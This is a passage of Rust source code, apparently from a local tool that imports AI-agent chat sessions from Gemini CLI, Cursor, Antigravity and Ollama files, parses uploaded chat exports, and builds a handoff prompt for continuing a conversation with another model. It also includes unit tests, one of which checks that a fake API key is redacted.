    // 3. Google Gemini CLI (v0.45+ JSONL + legacy JSON + `.project_root` / `projects.json` + `logs.json`) & Local Antigravity
    if !in_cloud_sandbox {
        let mut gemini_roots: Vec<(PathBuf, PathBuf)> = Vec::new();
        if let Some(gh) = std::env::var_os("GEMINI_CLI_HOME").map(PathBuf::from) {
            let gdir = if gh.ends_with(".gemini") {
                gh
            } else {
                gh.join(".gemini")
            };
            gemini_roots.push((gdir.join("tmp"), gdir));
        }
        if let Some(gd) = std::env::var_os("GEMINI_DATA_DIR").map(PathBuf::from) {
            gemini_roots.push((gd.clone(), gd));
        }
        for h in &homes {
            let ghome = h.join(".gemini");
            gemini_roots.push((ghome.join("tmp"), ghome.clone()));
            gemini_roots.push((h.join(".cache/.gemini/tmp"), ghome.clone()));
            gemini_roots.push((h.join(".config/gemini-cli/sessions"), ghome));
        }
        for r in &roaming_appdatas {
            gemini_roots.push((r.join("gemini-cli/sessions"), home_dir.join(".gemini")));
        }

        let mut visited_g_roots: HashSet<PathBuf> = HashSet::new();
        let mut gemini_seen = false;
        for (g_root, g_home) in gemini_roots {
            if !visited_g_roots.insert(g_root.clone()) || !g_root.is_dir() {
                continue;
            }
            gemini_seen = true;
            let proj_map = load_gemini_projects_map(&g_home);
            scan_into(
                &g_root,
                ExternalAgentSource::GeminiCli,
                &unshaped(),
                scan,
                &mut report,
            );

            let mut json_chats = Vec::new();
            collect_json_chat_files(&g_root, 0, 4, &mut json_chats);
            let mut gemini_json: Vec<(PathBuf, std::time::SystemTime)> = json_chats
                .into_iter()
                .map(|p| {
                    let m = file_mtime(&p);
                    (p, m)
                })
                .collect();
            sort_newest_first(&mut gemini_json);
            if gemini_json.len() > max_files {
                report.truncated_by_limit += gemini_json.len() - max_files;
                gemini_json.truncate(max_files);
            }
            for (jf, mtime) in gemini_json {
                report.scanned_files += 1;
                match parse_gemini_cli_json_file_with_map(&jf, Some(&proj_map)) {
                    Some(mut sess) => {
                        sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                        if scan.offer_whole(sess) {
                            report.note_source(ExternalAgentSource::GeminiCli, &g_root, true, 1);
                        }
                    }
                    None => report.unreadable_or_empty_files += 1,
                }
            }

            let gemini = ExternalAgentSource::GeminiCli;
            let logs_recovered = match scan.knows_all(gemini) {
                true => parse_gemini_logs_json_fallback(&g_root, &proj_map, &scan.ids_of(gemini)),
                // The next scan does it.
                false => Vec::new(),
            };
            if !logs_recovered.is_empty() {
                report.note_source(
                    ExternalAgentSource::GeminiCli,
                    &g_root,
                    true,
                    logs_recovered.len(),
                );
                for session in logs_recovered {
                    scan.offer_whole(session);
                }
            }
        }
        if !gemini_seen {
            report.note_source(
                ExternalAgentSource::GeminiCli,
                &home_dir.join(".gemini/tmp"),
                false,
                0,
            );
        }

        for h in &homes {
            for ag_dir in [
                h.join(".gemini/antigravity/brain"),
                h.join(".gemini/antigravity-cli"),
                h.join(".gemini/jetski/brain"),
            ] {
                if ag_dir.is_dir() {
                    scan_into(
                        &ag_dir,
                        ExternalAgentSource::Antigravity,
                        &unshaped(),
                        scan,
                        &mut report,
                    );
                }
            }
        }
    }

    // What follows has no part that could be broken off.
    if gentle_reading::is_stopped() {
        return report;
    }
    // 4. Antigravity Desktop & Cursor IDE read-only SQLite (`globalStorage/state.vscdb` cursorDiskKV + `workspaceStorage/*/state.vscdb`)
    let mut ide_seen: Vec<ExternalAgentSource> = Vec::new();
    for r in &roaming_appdatas {
        for (app_folder, src) in [
            ("Antigravity", ExternalAgentSource::Antigravity),
            ("Cursor", ExternalAgentSource::CursorIde),
        ] {
            let global_db = r.join(app_folder).join("User/globalStorage/state.vscdb");
            if global_db.is_file() {
                ide_seen.push(src);
                report.scanned_files += 1;
                let mtime = file_mtime(&global_db);
                let found = parse_ide_global_cursor_disk_kv(&global_db, src, 250);
                report.note_source(src, &global_db, true, found.len());
                for mut sess in found {
                    sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                    scan.offer_whole(sess);
                }
            }

            let ws_root = r.join(app_folder).join("User/workspaceStorage");
            if !ws_root.is_dir() {
                continue;
            }
            ide_seen.push(src);
            let Ok(entries) = std::fs::read_dir(&ws_root) else {
                continue;
            };
            let mut dbs: Vec<(PathBuf, std::time::SystemTime)> = entries
                .filter_map(|e| e.ok())
                .map(|e| e.path().join("state.vscdb"))
                .filter(|p| p.is_file())
                .map(|p| {
                    let m = file_mtime(&p);
                    (p, m)
                })
                .collect();
            sort_newest_first(&mut dbs);
            if dbs.len() > max_files {
                report.truncated_by_limit += dbs.len() - max_files;
                dbs.truncate(max_files);
            }
            for (vscdb, mtime) in dbs {
                report.scanned_files += 1;
                let found = parse_ide_vscdb_sessions(&vscdb, src);
                if found.is_empty() {
                    report.unreadable_or_empty_files += 1;
                }
                report.note_source(src, &ws_root, true, found.len());
                for mut sess in found {
                    sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                    scan.offer_whole(sess);
                }
            }
            report.note_source(src, &ws_root, true, 0);
        }
    }
    for src in [
        ExternalAgentSource::Antigravity,
        ExternalAgentSource::CursorIde,
    ] {
        if !ide_seen.contains(&src) && !report.sources.iter().any(|e| e.source == src.as_str()) {
            let hint = match src {
                ExternalAgentSource::Antigravity => "Antigravity/User/globalStorage",
                _ => "Cursor/User/globalStorage",
            };
            report.note_source(src, Path::new(hint), false, 0);
        }
    }

    // 5. Ollama Desktop App (`%LOCALAPPDATA%\Ollama\db.sqlite`, `~/Library/Application Support/Ollama/db.sqlite`)
    let mut ollama_dbs: Vec<PathBuf> = Vec::new();
    for l in &local_appdatas {
        push_unique_dir(&mut ollama_dbs, l.join("Ollama/db.sqlite"));
    }
    for r in &roaming_appdatas {
        push_unique_dir(&mut ollama_dbs, r.join("Ollama/db.sqlite"));
    }
    for db in ollama_dbs {
        if db.is_file() {
            report.scanned_files += 1;
            let mtime = file_mtime(&db);
            let found = parse_ollama_desktop_sqlite(&db, 250);
            report.note_source(ExternalAgentSource::OllamaApp, &db, true, found.len());
            for mut sess in found {
                sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                scan.offer_whole(sess);
            }
        }
    }

    // 6. Morse Private API local session vault (`~/.mirk/morse_sessions/*.jsonl`)
    let mut morse_dirs: Vec<PathBuf> = Vec::new();
    for h in &homes {
        push_unique_dir(&mut morse_dirs, crate::morse_agent::morse_sessions_dir(h));
    }
    for mdir in morse_dirs {
        if mdir.is_dir() {
            let found = crate::morse_agent::parse_morse_sessions_dir(&mdir, max_files);
            report.scanned_files += found.len();
            report.note_source(ExternalAgentSource::MorseApi, &mdir, true, found.len());
            for session in found {
                scan.offer_whole(session);
            }
        }
    }

    report
}

/// Reads Cursor IDE's local `state.vscdb` in strict `SQLITE_OPEN_READ_ONLY` mode to extract recent Composer prompts.
pub fn parse_cursor_vscdb_readonly(vscdb_path: &Path) -> Option<ImportedAgentSession> {
    parse_ide_vscdb_readonly(vscdb_path, ExternalAgentSource::CursorIde)
}

/// First conversation of [`parse_ide_vscdb_sessions`] (kept for API compatibility).
pub fn parse_ide_vscdb_readonly(
    vscdb_path: &Path,
    source: ExternalAgentSource,
) -> Option<ImportedAgentSession> {
    parse_ide_vscdb_sessions(vscdb_path, source)
        .into_iter()
        .next()
}

fn vscdb_item(conn: &rusqlite::Connection, key: &str) -> Option<Value> {
    use rusqlite::types::Value as SqlValue;
    let raw: SqlValue = conn
        .query_row("SELECT value FROM ItemTable WHERE key = ?1", [key], |r| {
            r.get(0)
        })
        .ok()?;
    let text = match raw {
        SqlValue::Text(t) => t,
        SqlValue::Blob(b) => String::from_utf8_lossy(&b).into_owned(),
        _ => return None,
    };
    serde_json::from_str(&text).ok()
}

/// Whether the IDE keeps its chats with their answers in the database of all projects. Only the start
/// of an index is looked at, because that database can be gigabytes long.
fn has_global_chats(vscdb_path: &Path) -> bool {
    let user_dir = vscdb_path.ancestors().nth(3);
    let global = user_dir.map(|dir| dir.join("globalStorage/state.vscdb"));
    let Some(global) = global.filter(|path| path.is_file()) else {
        return false;
    };
    rusqlite::Connection::open_with_flags(
        global,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    )
    .and_then(|conn| {
        conn.query_row(
            "SELECT EXISTS(SELECT 1 FROM cursorDiskKV WHERE key >= 'bubbleId:' AND key < 'bubbleId;')",
            [],
            |r| r.get(0),
        )
    })
    .unwrap_or(false)
}

/// Extracts the conversations stored in an IDE workspace `state.vscdb`.
///
/// NOT verified against real Cursor / Antigravity files (none available while this was written);
/// it is defensive about shape. Handled:
/// * `aiService.prompts` / `jetskiStateSync.agentManagerInitState`: array of `{text}` ->
///   user-only turns (these keys hold prompts, the assistant's replies are not stored there). Left
///   out when the IDE has its chats elsewhere: these are the questions of all of them once more.
/// * `workbench.panel.aichat.view.aichat.chatdata`: `{tabs:[{tabId, chatTitle, bubbles:[{type,
///   text|rawText}]}]}` -> one conversation per tab with both roles (the layout older Cursor
///   builds used; newer builds keep composer chats in `cursorDiskKV`, which is NOT read).
pub fn parse_ide_vscdb_sessions(
    vscdb_path: &Path,
    source: ExternalAgentSource,
) -> Vec<ImportedAgentSession> {
    let Ok(conn) = rusqlite::Connection::open_with_flags(
        vscdb_path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    ) else {
        return Vec::new();
    };

    // Attempt to read sibling `workspace.json` to get the real project folder name & path
    let mut folder = format!("{}-workspace", source.as_str().trim_end_matches("_ide"));
    let mut working_dir = None;
    if let Some(ws_dir) = vscdb_path.parent() {
        let ws_json = ws_dir.join("workspace.json");
        if let Ok(raw_ws) = std::fs::read_to_string(ws_json) {
            if let Ok(ws_val) = serde_json::from_str::<Value>(&raw_ws) {
                if let Some(uri) = ws_val.get("folder").and_then(Value::as_str) {
                    let clean = file_uri_to_path(uri);
                    working_dir = Some(clean.clone());
                    if let Some(seg) = last_path_segment(&clean) {
                        folder = seg;
                    }
                }
            }
        }
    }
    let ws_hash = vscdb_path
        .parent()
        .and_then(|p| p.file_name())
        .and_then(|s| s.to_str())
        .unwrap_or("ide-ws");
    let short_id: String = ws_hash.chars().take(12).collect();
    let prefix = if source == ExternalAgentSource::Antigravity {
        "ag"
    } else {
        "cur"
    };
    let make = |id: String, title: Option<String>, turns: Vec<ImportedTurn>| {
        let title = title
            .filter(|t| !t.trim().is_empty())
            .or_else(|| {
                turns
                    .iter()
                    .find(|t| t.role == "user")
                    .map(|t| title_from_text(&t.content))
            })
            .unwrap_or_else(|| format!("{} chat", source.display_name()));
        ImportedAgentSession {
            source,
            external_session_id: id,
            folder: folder.clone(),
            working_dir: working_dir.clone(),
            title,
            resume_cmd: None,
            subagent_count: 0,
            touched_files: Vec::new(),
            turns,
            transcript_path: vscdb_path.to_string_lossy().to_string(),
            bad_lines: 0,
            remote: false,
            remote_ids: Vec::new(),
        }
    };

    let mut out = Vec::new();

    // Prompt lists (user-only).
    let mut prompt_turns = Vec::new();
    for key in ["aiService.prompts", "jetskiStateSync.agentManagerInitState"] {
        if let Some(arr) = vscdb_item(&conn, key).and_then(|v| v.as_array().cloned()) {
            for item in &arr {
                if let Some(txt) = item.get("text").and_then(Value::as_str) {
                    if !txt.trim().is_empty() {
                        prompt_turns.push(ImportedTurn {
                            role: "user".to_string(),
                            content: redact_sensitive_text(txt.trim()),
                            model_hint: Some(source.display_name().to_string()),
                            tool_actions: Vec::new(),
                            timestamp: None,
                            key: None,
                        });
                    }
                }
            }
        }
    }
    if !prompt_turns.is_empty() && !has_global_chats(vscdb_path) {
        out.push(make(format!("{prefix}-{short_id}"), None, prompt_turns));
    }

    // Chat tabs with bubbles (both roles).
    if let Some(tabs) = vscdb_item(&conn, "workbench.panel.aichat.view.aichat.chatdata")
        .and_then(|v| v.get("tabs").and_then(Value::as_array).cloned())
    {
        for (i, tab) in tabs.iter().enumerate() {
            let mut turns = Vec::new();
            for b in tab
                .get("bubbles")
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
            {
                let role = match b.get("type").and_then(Value::as_str) {
                    Some("user") => "user",
                    Some("ai" | "assistant" | "bot") => "assistant",
                    _ => continue,
                };
                let text = b
                    .get("text")
                    .or_else(|| b.get("rawText"))
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .trim();
                if text.is_empty() {
                    continue;
                }
                turns.push(ImportedTurn {
                    role: role.to_string(),
                    content: redact_sensitive_text(text),
                    model_hint: Some(source.display_name().to_string()),
                    tool_actions: Vec::new(),
                    timestamp: None,
                    key: b
                        .get("id")
                        .and_then(Value::as_str)
                        .filter(|s| !s.is_empty())
                        .map(|id| format!("ide:{id}")),
                });
            }
            if turns.is_empty() {
                continue;
            }
            let tab_id: String = tab
                .get("tabId")
                .and_then(Value::as_str)
                .map(|s| s.chars().filter(|c| c.is_alphanumeric()).take(12).collect())
                .filter(|s: &String| !s.is_empty())
                .unwrap_or_else(|| format!("tab{i}"));
            let title = tab
                .get("chatTitle")
                .and_then(Value::as_str)
                .map(|t| t.chars().take(60).collect::<String>());
            out.push(make(format!("{prefix}-{short_id}-{tab_id}"), title, turns));
        }
    }
    out
}

/// Parses an uploaded `.jsonl` or `.json` chat export; returns the FIRST conversation (see
/// [`parse_raw_transcript_payload_all`] for files holding several).
pub fn parse_raw_transcript_payload(
    filename: &str,
    content: &str,
    folder_override: Option<&str>,
    source_override: Option<ExternalAgentSource>,
) -> Option<ImportedAgentSession> {
    parse_raw_transcript_payload_all(filename, content, folder_override, source_override)
        .into_iter()
        .next()
}

fn raw_message_text(m: &Value) -> String {
    match m.get("text").or_else(|| m.get("content")) {
        Some(Value::String(s)) => s.clone(),
        Some(Value::Array(blocks)) => blocks
            .iter()
            .filter(|b| {
                matches!(
                    b.get("type").and_then(Value::as_str),
                    None | Some("text" | "output_text" | "input_text")
                )
            })
            .filter_map(|b| b.get("text").and_then(Value::as_str))
            .collect::<Vec<_>>()
            .join("\n"),
        _ => String::new(),
    }
}

fn raw_conversation_to_session(
    conv: &Value,
    filename: &str,
    source: ExternalAgentSource,
    folder: &str,
) -> Option<ImportedAgentSession> {
    let msgs = conv
        .get("chat_messages")
        .or_else(|| conv.get("messages"))
        .and_then(Value::as_array)?;
    let mut turns = Vec::new();
    for m in msgs {
        let sender = m
            .get("sender")
            .or_else(|| m.get("role"))
            .and_then(Value::as_str)
            .unwrap_or("user");
        // `system` / `tool` / `function` rows are plumbing, not assistant speech.
        let role = match sender {
            "human" | "user" => "user",
            "assistant" | "ai" | "model" | "gemini" => "assistant",
            _ => continue,
        };
        let txt = raw_message_text(m);
        let is_context = source == ExternalAgentSource::GeminiCli && is_gemini_context(&txt);
        if txt.trim().is_empty() || is_context {
            continue;
        }
        turns.push(ImportedTurn {
            role: role.to_string(),
            content: redact_sensitive_text(txt.trim()),
            model_hint: Some(source.display_name().to_string()),
            tool_actions: Vec::new(),
            timestamp: m
                .get("created_at")
                .or_else(|| m.get("timestamp"))
                .and_then(Value::as_str)
                .map(ToString::to_string),
            key: m
                .get("uuid")
                .or_else(|| m.get("id"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(|id| format!("raw:{id}")),
        });
    }
    if turns.is_empty() {
        return None;
    }
    let title = conv
        .get("name")
        .or_else(|| conv.get("title"))
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(|s| s.chars().take(60).collect())
        .unwrap_or_else(|| title_from_text(&turns[0].content));
    let clean_stem: String = filename
        .chars()
        .filter(|c| c.is_alphanumeric() || *c == '-')
        .take(14)
        .collect();
    // A stable id from the conversation's own identity keeps a re-upload of the same chat an
    // update. Without one, the id embeds a digest of the conversation's first turns (not of the
    // whole content, which changes when the chat grows).
    let native_id: Option<String> = ["uuid", "id", "conversation_id", "sessionId"]
        .iter()
        .find_map(|k| conv.get(*k).and_then(Value::as_str))
        .map(|s| {
            s.chars()
                .filter(|c| c.is_alphanumeric() || *c == '-')
                .take(64)
                .collect()
        })
        .filter(|s: &String| !s.is_empty());
    let external_session_id = match native_id {
        Some(id) => format!("imp-{id}"),
        None => {
            let seed: String = turns
                .iter()
                .take(3)
                .map(|t| format!("{}\n{}\n", t.role, t.content))
                .collect();
            format!(
                "imp-{clean_stem}-{}",
                &hex::encode(sha2::Sha256::digest(seed.as_bytes()))[..16]
            )
        }
    };
    Some(ImportedAgentSession {
        source,
        external_session_id,
        folder: folder.to_string(),
        working_dir: None,
        title,
        resume_cmd: None,
        subagent_count: 0,
        touched_files: Vec::new(),
        turns,
        transcript_path: filename.to_string(),
        bad_lines: 0,
        remote: false,
        remote_ids: Vec::new(),
    })
}

/// Parses an uploaded `.jsonl` or `.json` chat export (Claude Code, Antigravity, Codex, Claude Web)
/// into ALL conversations it holds: a JSON array of chats, a pretty-printed object, a Claude app
/// `conversations.json`, or one JSONL transcript.
pub fn parse_raw_transcript_payload_all(
    filename: &str,
    content: &str,
    folder_override: Option<&str>,
    source_override: Option<ExternalAgentSource>,
) -> Vec<ImportedAgentSession> {
    let target_folder = folder_override
        .filter(|s| !s.trim().is_empty())
        .unwrap_or("imported")
        .to_string();

    let inferred_source = source_override.unwrap_or_else(|| {
        let lower = filename.to_lowercase();
        if lower.contains("claude") || content.contains("\"sessionId\"") {
            ExternalAgentSource::ClaudeCode
        } else if lower.contains("antigravity") || lower.contains("transcript") {
            ExternalAgentSource::Antigravity
        } else if lower.contains("codex") || lower.contains("rollout") {
            ExternalAgentSource::CodexCli
        } else {
            ExternalAgentSource::ClaudeCode
        }
    });

    // Case 1: one JSON document (array of chats, single chat, or `{conversations:[...]}`).
    let trimmed = content.trim().trim_start_matches('\u{feff}');
    if trimmed.starts_with('[') || trimmed.starts_with('{') {
        if let Ok(val) = serde_json::from_str::<Value>(trimmed) {
            let convs: Vec<&Value> = match &val {
                Value::Array(a) => a.iter().collect(),
                Value::Object(o) => match o.get("conversations").and_then(Value::as_array) {
                    Some(a) => a.iter().collect(),
                    None => vec![&val],
                },
                _ => Vec::new(),
            };
            // Claude app export (`chat_messages`): reuse its dedicated importer.
            if convs.iter().any(|c| c.get("chat_messages").is_some()) {
                if let Ok(mut sessions) = crate::claude_export::parse_claude_export_json(trimmed) {
                    if !sessions.is_empty() {
                        if folder_override.is_some() {
                            for s in &mut sessions {
                                s.folder.clone_from(&target_folder);
                            }
                        }
                        return sessions;
                    }
                }
            }
            let sessions: Vec<ImportedAgentSession> = convs
                .into_iter()
                .filter_map(|c| {
                    raw_conversation_to_session(c, filename, inferred_source, &target_folder)
                })
                .collect();
            if !sessions.is_empty() {
                return sessions;
            }
        }
    }

    // Case 2: JSONL transcript lines. Parsed straight from memory: no temp file, so there is no
    // predictable path to race or symlink, and concurrent uploads cannot clobber each other.
    if content.len() > MAX_TRANSCRIPT_BYTES {
        return Vec::new();
    }
    let hint = Path::new(filename)
        .file_name()
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("upload.jsonl"));
    let mut parsed =
        if inferred_source == ExternalAgentSource::ClaudeCode && content.contains("\"message\"") {
            parse_claude_code_jsonl_str(&hint, content).ok().flatten()
        } else {
            parse_generic_agent_jsonl_str(&hint, content, inferred_source, &target_folder)
                .ok()
                .flatten()
        };

    if let Some(ref mut sess) = parsed {
        if folder_override.is_some() {
            sess.folder = target_folder;
        }
    }
    parsed.into_iter().collect()
}

/// Keeps both ends of a long turn. Corrections and new requests often appear at the end.
fn handoff_excerpt(text: &str, limit: usize) -> String {
    let text = text.trim();
    if text.chars().nth(limit).is_none() {
        return text.to_owned();
    }
    let head = limit / 2;
    let tail = limit - head;
    let head_end = text.char_indices().nth(head).unwrap().0;
    let tail_start = text.char_indices().rev().nth(tail - 1).unwrap().0;
    format!("{}\n[…]\n{}", &text[..head_end], &text[tail_start..])
}

/// Builds the continuation context from the latest user request, recent exchanges in order,
/// and paths observed by the source agent.
pub fn compile_handoff_capsule(
    from_source: &str,
    to_model_name: &str,
    to_effort: &str,
    turns: &[(String, String)],
    touched_files: &[String],
) -> HandoffCapsule {
    let raw_transcript_tokens: usize = turns
        .iter()
        .map(|(role, content)| estimate_tokens(role) + estimate_tokens(content))
        .sum();
    let latest_request = turns
        .iter()
        .rposition(|(role, text)| role == "user" && !text.trim().is_empty());
    let objective = latest_request
        .map(|i| handoff_excerpt(&turns[i].1, 4096))
        .unwrap_or_else(|| "Continue the current session seamlessly".to_string());

    let mut recent: Vec<_> = turns
        .iter()
        .enumerate()
        .rev()
        .filter(|(_, (_, text))| !text.trim().is_empty())
        .take(8)
        .collect();
    recent.reverse();
    if let Some((i, turn)) = turns
        .iter()
        .enumerate()
        .find(|(_, (role, text))| role == "user" && !text.trim().is_empty())
    {
        if recent.first().is_some_and(|(first, _)| i < *first) {
            recent.insert(0, (i, turn));
        }
    }
    let mut context = Vec::with_capacity(recent.len());
    let mut key_decisions = Vec::new();
    for (i, (role, content)) in recent {
        let text = if Some(i) == latest_request {
            "(latest user request shown above)".to_owned()
        } else {
            handoff_excerpt(content, 320)
        };
        if role == "assistant" {
            key_decisions.push(text.clone());
        }
        context.push(format!("{role}: {text}"));
    }

    // Preserve complete paths up to the prompt budget. A clipped file name could name
    // an entirely different file. Deduplicate paths shared by imported tools and local diffs.
    let mut seen = HashSet::new();
    let mut included_files = Vec::new();
    let mut remaining_bytes = 4096usize;
    for path in touched_files {
        if !path.is_empty() && seen.insert(path) && path.len() + 2 <= remaining_bytes {
            remaining_bytes -= path.len() + 2;
            included_files.push(path.clone());
        }
    }

    let files_list = if seen.is_empty() {
        "No files recorded".to_string()
    } else {
        let mut files = included_files.join(", ");
        let omitted = seen.len() - included_files.len();
        if omitted > 0 {
            files.push_str(&format!(" ({omitted} additional paths omitted)"));
        }
        files
    };

    let system_handoff_prompt = format!(
        "[MIRK CROSS-AGENT STATE CAPSULE]\n\
         Source Agent : {from_source}\n\
         Target Model : {to_model_name} (Effort: {to_effort})\n\
         Latest user request: {objective}\n\
         Conversation (chronological):\n{}\n\
         Touched Files: {files_list}\n\
         Instruction  : Use this conversation summary as context and check the current state before continuing.",
        context.join("\n")
    );

    let capsule_tokens = estimate_tokens(&system_handoff_prompt);
    let saved = raw_transcript_tokens.saturating_sub(capsule_tokens);
    let saved_tokens_pct = 100.0 * saved as f64 / raw_transcript_tokens.max(1) as f64;

    HandoffCapsule {
        from_source: from_source.to_string(),
        to_model_name: to_model_name.to_string(),
        to_effort: to_effort.to_string(),
        objective,
        key_decisions,
        touched_files: included_files,
        raw_transcript_tokens,
        capsule_tokens,
        saved_tokens_pct,
        system_handoff_prompt,
    }
}

fn decode_claude_project_slug(slug: &str) -> String {
    slug.trim_matches('-')
        .rsplit('-')
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or("claude-project")
        .to_string()
}

/// The transcripts below a folder.
#[derive(Default)]
struct TranscriptFiles {
    /// With the time of the last change, as the folder tells it.
    files: Vec<(PathBuf, std::time::SystemTime)>,
    /// How many transcripts of subagents a session has, by the folder of the session.
    subagents: HashMap<PathBuf, usize>,
    /// A folder is there but could not be read.
    is_partial: bool,
}

fn collect_jsonl_files(dir: &Path, depth: usize, max_depth: usize, out: &mut TranscriptFiles) {
    if depth > max_depth {
        return;
    }
    let entries = match std::fs::read_dir(dir) {
        Ok(entries) => entries,
        Err(err) => {
            out.is_partial |= err.kind() != std::io::ErrorKind::NotFound;
            return;
        }
    };
    for entry in entries {
        let Ok(entry) = entry else {
            out.is_partial = true;
            continue;
        };
        let name = entry.file_name();
        if is_folder(&entry) {
            match name.to_str() {
                Some("subagents") => {
                    let count = count_jsonl_files(&entry.path());
                    out.subagents.insert(dir.to_path_buf(), count);
                }
                // What tools printed.
                Some("tool-results") => {}
                _ => collect_jsonl_files(&entry.path(), depth + 1, max_depth, out),
            }
        } else if is_jsonl(&name) {
            let changed = entry.metadata().and_then(|m| m.modified());
            let changed = changed.unwrap_or(std::time::UNIX_EPOCH);
            out.files.push((entry.path(), changed));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_claude_code_jsonl_with_subagents_and_redacts_secrets() {
        let tmp = std::env::temp_dir().join(format!("mirk-cc-test-{}", std::process::id()));
        let proj_dir = tmp.join("-Users-dev-devsly-platform");
        let sub_dir = proj_dir.join("sess-cc-99").join("subagents");
        std::fs::create_dir_all(&sub_dir).unwrap();

        std::fs::write(sub_dir.join("agent-1.jsonl"), "{\"type\":\"assistant\"}\n").unwrap();

        let jsonl = concat!(
            r#"{"type":"user","sessionId":"sess-cc-99","cwd":"/Users/dev/devsly-platform","message":{"role":"user","content":"Webhook imza doğrulamasını ekle key sk-ant-1234567890abcdef"}}"#,
            "\n",
            r#"{"type":"assistant","sessionId":"sess-cc-99","message":{"model":"claude-sonnet-5-5","content":[{"type":"text","text":"HMAC-SHA256 imza doğrulayıcısı eklendi ama kota sınırına yaklaşıldı."},{"type":"tool_use","name":"Edit","input":{"file_path":"app/Http/Middleware/VerifyWebhook.php"}}]}}"#,
            "\n"
        );
        let main_file = proj_dir.join("sess-cc-99.jsonl");
        std::fs::write(&main_file, jsonl).unwrap();

        let imported = parse_claude_code_jsonl_file(&main_file)
            .unwrap()
            .expect("Expected parsed Claude Code session");
        assert_eq!(imported.source, ExternalAgentSource::ClaudeCode);
        assert_eq!(imported.folder, "devsly-platform");
        assert_eq!(imported.subagent_count, 1);
        assert_eq!(
            imported.resume_cmd.as_deref(),
            Some("claude --resume sess-cc-99")
        );
        assert!(imported.turns[0].content.contains("[REDACTED_SECRET]"));
        assert!(!imported.turns[0]
            .content
            .contains("sk-ant-1234567890abcdef"));
        assert_eq!(
            imported.touched_files,
            vec!["app/Http/Middleware/VerifyWebhook.php".to_string()]
        );

        let _ = std::fs::remove_dir_all(&tmp);
    }

    fn tmp_dir(tag: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!(
            "mirk-imp-{tag}-{}-{}",
            std::process::id(),
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    /// What a scan told about a session. The messages are there only if it was read.
    struct Listed {
        session: ImportedAgentSession,
        is_read: bool,
    }

    impl std::ops::Deref for Listed {
        type Target = ImportedAgentSession;
        fn deref(&self) -> &ImportedAgentSession {
            &self.session
        }
    }

    /// Stands for a store that has every session it was given, unless it `refuses` them.
    #[derive(Default)]
    struct Store {
        listed: Vec<Listed>,
        refuses: bool,
    }

    impl SessionSink for Store {
        fn needs(&mut self, found: &FoundSession) -> bool {
            let is_needed = found.stored_mark().is_none();
            if !is_needed {
                self.listed.push(Listed {
                    session: found.session.clone(),
                    is_read: false,
                });
            }
            is_needed
        }

        fn store(&mut self, session: ImportedAgentSession) -> Option<Option<u64>> {
            self.listed.push(Listed {
                session,
                is_read: true,
            });
            (!self.refuses).then_some(Some(1))
        }
    }

    fn scan_folder(
        root: &Path,
        source: ExternalAgentSource,
        known: &KnownTranscripts,
    ) -> (Vec<Listed>, ScanReport) {
        let mut store = Store::default();
        let mut scan = Scan::new(Some(known), &mut store);
        let (_, report) = scan_transcript_directory(root, source, 100, &unshaped(), &mut scan);
        (store.listed, report)
    }

    fn set_mtime(path: &Path, secs_after_epoch: u64) {
        let f = std::fs::OpenOptions::new().write(true).open(path).unwrap();
        f.set_modified(std::time::UNIX_EPOCH + std::time::Duration::from_secs(secs_after_epoch))
            .unwrap();
    }

    // R3: 60 sessions + 60 sub-agent files: the newest N sessions must all come through, the
    // limit applies AFTER filtering sub-agent files and sorting by modification time.
    #[test]
    fn scan_sorts_by_mtime_and_filters_before_limit() {
        let root = tmp_dir("r3");
        let proj = root.join("-home-u-app");
        for i in 0..60u64 {
            let id = format!("{i:08x}-0000-4000-8000-000000000000");
            let main = proj.join(format!("{id}.jsonl"));
            std::fs::create_dir_all(proj.join(&id).join("subagents")).unwrap();
            std::fs::write(
                &main,
                format!(
                    "{{\"type\":\"user\",\"uuid\":\"u{i}\",\"sessionId\":\"{id}\",\"message\":{{\"role\":\"user\",\"content\":\"prompt {i}\"}}}}\n"
                ),
            )
            .unwrap();
            set_mtime(&main, 1_700_000_000 + i * 100);
            // Sub-agent file, newer than every main file: used to eat the 50-file quota.
            let sub = proj
                .join(&id)
                .join("subagents")
                .join(format!("agent-{i}.jsonl"));
            std::fs::write(
                &sub,
                "{\"type\":\"user\",\"isSidechain\":true,\"message\":{\"content\":\"sub\"}}\n",
            )
            .unwrap();
            set_mtime(&sub, 1_800_000_000 + i);
        }
        let (sessions, report) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            20,
        );
        assert_eq!(sessions.len(), 20);
        assert_eq!(report.skipped_subagent_files, 60);
        assert_eq!(report.truncated_by_limit, 40);
        let mut prompts: Vec<String> = sessions
            .iter()
            .map(|s| s.turns[0].content.clone())
            .collect();
        prompts.sort();
        let mut expected: Vec<String> = (40..60).map(|i| format!("prompt {i}")).collect();
        expected.sort();
        assert_eq!(prompts, expected, "the 20 most recent sessions");
        // Unlimited: everything.
        let (all, rep) = scan_external_transcript_directory_with_report(
            &root,
            ExternalAgentSource::ClaudeCode,
            1000,
        );
        assert_eq!(all.len(), 60);
        assert_eq!(rep.truncated_by_limit, 0);
        let _ = std::fs::remove_dir_all(&root);
    }

    fn claude_line(uuid: &str, text: &str) -> String {
        format!(
            "{{\"type\":\"user\",\"uuid\":\"{uuid}\",\"message\":{{\"content\":\"{text}\"}}}}\n"
        )
    }

    fn append(path: &Path, text: &str) {
        use std::io::Write;
        let mut f = std::fs::OpenOptions::new().append(true).open(path).unwrap();
        f.write_all(text.as_bytes()).unwrap();
    }

    #[test]
    fn a_repeated_scan_opens_only_transcripts_that_changed() {
